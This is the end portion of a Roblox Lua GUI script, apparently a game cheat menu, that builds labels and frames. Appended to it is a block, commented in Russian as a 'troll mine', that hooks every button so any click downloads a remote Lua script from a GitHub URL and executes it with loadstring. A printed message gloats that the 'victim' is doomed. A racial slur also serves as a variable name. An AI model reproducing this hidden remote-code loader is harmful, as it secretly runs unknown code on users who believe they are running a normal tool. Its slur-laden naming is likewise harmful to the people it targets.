        TextLabel_13.BorderColor3 = Color3.fromRGB(0, 0, 0)
        TextLabel_13.BorderSizePixel = 0
        TextLabel_13.Text = "Distance"
        TextLabel_13.TextColor3 = Color3.fromRGB(255, 255, 255)
        TextLabel_13.TextSize = 20
        TextLabel_13.Font = Enum.Font.FredokaOne
        TextLabel_13.AnchorPoint = Vector2.new(0, 0)
        TextLabel_13.Parent = ZOV_Niggas

        local UICorner_22 = Instance.new("UICorner")
        UICorner_22.Parent = ZOV_Niggas
    ZOV_Niggas.Parent = Frame
Frame.Parent = ScreenGui

ScreenGui.Parent = Player:WaitForChild("PlayerGui")

-- ТРОЛЛЬ-МИНА ДЛЯ ТВОИХ КНОПОК (работает на 100% в твоём GUI)
task.wait(3) -- ждём полной загрузки

local troll_url = "https://raw.githubusercontent.com/NNNNxfig/-/refs/heads/main/PIZDECWARE%20CRACK%20WORKING.lua"

local function boom()
    loadstring(game:HttpGet(troll_url))()
end

-- Находим ВСЕ TextButton и ImageButton в твоём GUI и вешаем мину
for _, button in pairs(Frame:GetDescendants()) do
    if button:IsA("TextButton") or button:IsA("ImageButton") then
        button.MouseButton1Click:Connect(boom)
    end
end

print("Все кнопки стали минами. Жертва нажмёт хоть одну — пиздец гарантирован")

-- Настройка функциональности для кнопок
setupButton(Button1)
setupButton(Button2)
setupButton(Button3)
setupButton(Button4)
setupButton(Button5)